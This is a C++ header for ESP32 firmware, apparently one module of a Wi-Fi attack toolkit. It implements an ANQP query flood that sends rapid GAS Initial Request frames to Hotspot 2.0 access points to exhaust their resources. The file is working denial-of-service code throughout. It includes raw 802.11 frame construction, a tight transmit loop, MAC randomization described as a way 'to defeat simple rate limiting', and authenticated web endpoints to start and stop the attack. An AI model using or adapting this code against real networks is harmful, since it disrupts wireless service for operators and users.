#pragma once
// anqp_flood.h — ANQP (Access Network Query Protocol) query flood.
// Sends rapid Generic Advertisement Service (GAS) Initial Request frames
// to Hotspot 2.0 / Passpoint APs, triggering resource exhaustion.
// Prefix: af_

#include <Arduino.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include "frames.h"
#include "module.h"
#include "safety.h"

static bool af_running = false;
static TaskHandle_t af_task = nullptr;
static volatile uint32_t af_errors = 0;
static uint8_t af_bssid[6] = {0xff, 0xff, 0xff, 0xff, 0xff, 0xff};
static uint8_t af_src[6] = {0xde, 0xad, 0xbe, 0xef, 0xc0, 0xde};
static uint8_t af_ch = 0;
static uint32_t af_sent = 0;
static uint8_t af_dialog_token = 1;
static bool af_rotate_src = true;

static String af_get(const String &q, const char *k) {
  int i = q.indexOf(String(k) + "=");
  if (i < 0)
    return "";
  i += strlen(k) + 1;
  int e = q.indexOf('&', i);
  return q.substring(i, e < 0 ? q.length() : e);
}

// GAS Initial Request frame body — ANQP query for all infoelement IDs
static size_t af_build_gas_req(uint8_t *buf, const uint8_t *dst, const uint8_t *src,
                               uint8_t dialog_token) {
  // 802.11 management frame header (24 bytes)
  uint8_t *p = buf;
  // Frame control: type=00 (mgmt), subtype=1101 (action)
  *p++ = 0xd4;
  *p++ = 0x00;
  // Duration
  *p++ = 0x3a;
  *p++ = 0x01;
  memcpy(p, dst, 6);
  p += 6;  // RA
  memcpy(p, src, 6);
  p += 6;  // TA
  memcpy(p, dst, 6);
  p += 6;  // BSSID
  // Seq control
  *p++ = 0x00;
  *p++ = 0x00;

  // Action frame: category=4 (Public), action=10 (GAS Initial Request)
  *p++ = 0x04;  // category: Public
  *p++ = 0x0a;  // action: GAS Initial Request
  *p++ = dialog_token;

  // Advertisement Protocol element (ID=108, len=2)
  *p++ = 0x6c;
  *p++ = 0x02;
  *p++ = 0x7f;  // pause on no outstanding ANQP response
  *p++ = 0x00;  // Advertisement Protocol ID: ANQP

  // ANQP Query List (all info IDs)
  static const uint16_t anqp_ids[] = {257, 258, 259, 260, 261, 263, 264, 268, 269, 270};
  uint8_t query_len = sizeof(anqp_ids) + 4;
  *p++ = query_len;
  *p++ = 0x00;  // query request length (LE16)

  // ANQP element header: info ID 56797 (0xdddd vendor specific) or use proper ANQP header
  *p++ = 0x01;
  *p++ = 0x04;  // Info ID: ANQP Query List (0x0401 in LE)
  uint16_t inner_len = sizeof(anqp_ids);
  *p++ = (uint8_t)(inner_len);
  *p++ = 0x00;
  for (size_t i = 0; i < sizeof(anqp_ids) / sizeof(anqp_ids[0]); i++) {
    *p++ = (uint8_t)(anqp_ids[i] & 0xff);
    *p++ = (uint8_t)(anqp_ids[i] >> 8);
  }

  return (size_t)(p - buf);
}

static void af_run(void *) {
  uint8_t frame[192];
  af_errors = 0;
  while (af_running) {
    if (!safety_rate_ok(1)) {
      vTaskDelay(pdMS_TO_TICKS(50));
      continue;
    }

    if (af_rotate_src) {
      // Randomize source MAC each burst to defeat simple rate limiting
      esp_fill_random(af_src, 6);
      af_src[0] = (af_src[0] & 0xfe) | 0x02;  // locally administered, unicast
    }

    size_t n = af_build_gas_req(frame, af_bssid, af_src, af_dialog_token++);
    if (af_dialog_token == 0)
      af_dialog_token = 1;

    esp_err_t err = esp_wifi_80211_tx(WIFI_IF_AP, frame, n, false);
    if (err != ESP_OK)
      err = esp_wifi_80211_tx(WIFI_IF_STA, frame, n, false);

    if (err == ESP_OK)
      af_sent++;
    else {
      if (++af_errors == 1)
        Serial.printf("[anqp_flood] TX: %s\n", esp_err_to_name(err));
    }

    vTaskDelay(pdMS_TO_TICKS(8));
  }
  af_task = nullptr;
  vTaskDelete(nullptr);
}

static bool af_start(const String &q) {
  String bs = af_get(q, "bssid");
  if (bs.length() != 17)
    return false;
  unsigned _b[6] = {0};
  if (sscanf(bs.c_str(), "%x:%x:%x:%x:%x:%x", &_b[0], &_b[1], &_b[2], &_b[3], &_b[4], &_b[5]) != 6)
    return false;
  for (int i = 0; i < 6; i++)
    af_bssid[i] = (uint8_t)_b[i];

  String ch = af_get(q, "ch");
  if (ch.length())
    af_ch = ch.toInt();
  String rot = af_get(q, "rotate");
  if (rot.length())
    af_rotate_src = (rot != "0");

  if (af_ch)
    esp_wifi_set_channel(af_ch, WIFI_SECOND_CHAN_NONE);
  af_sent = 0;
  af_errors = 0;
  af_dialog_token = 1;
  af_running = true;
  xTaskCreate(af_run, "anqp_flood", 4096, nullptr, 5, &af_task);
  return true;
}

static void af_stop() {
  af_running = false;
}

static void af_routes() {
  extern WebServer server;
  server.on("/api/anqp_flood/start", HTTP_POST, []() {
    if (!auth_check()) {
      auth_reject();
      return;
    }
    String q;
    for (int i = 0; i < server.args(); i++) {
      if (i)
        q += '&';
      q += server.argName(i) + '=' + server.arg(i);
    }
    bool ok = tool_start("anqp_flood", q);
    server.send(200, "application/json", ok ? "{\"ok\":1}" : "{\"ok\":0,\"err\":\"busy\"}");
  });
  server.on("/api/anqp_flood/stop", HTTP_POST, []() {
    if (!auth_check()) {
      auth_reject();
      return;
    }
    tool_stop("anqp_flood");
    server.send(200, "application/json", "{\"ok\":1}");
  });
  server.on("/api/anqp_flood/status", HTTP_GET, []() {
    if (!auth_check()) {
      auth_reject();
      return;
    }
    server.send(200, "application/json",
                "{\"running\":" + String(af_running ? 1 : 0) + ",\"sent\":" + String(af_sent) +
                    ",\"errors\":" + String(af_errors) + ",\"msg\":\"sent " + String(af_sent) +
                    " errors " + String(af_errors) + "\"}");
  });
}
